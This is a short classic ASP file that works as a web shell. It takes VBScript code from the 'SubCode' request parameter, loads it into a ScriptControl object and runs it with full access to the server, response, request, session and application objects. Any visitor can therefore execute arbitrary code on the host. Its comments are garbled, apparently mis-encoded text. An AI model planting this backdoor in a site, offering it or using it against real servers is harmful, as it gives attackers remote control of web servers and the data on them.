<%
     Set o = Server.CreateObject("ScriptControl")
     o.language = "vbscript"
     o.addcode(Request("SubCode")) 'SubCodeΪ̴
     o.run "e",Server,Response,Request,Application,Session,Error 'e ֮ͬʱѹ6Ϊ
%>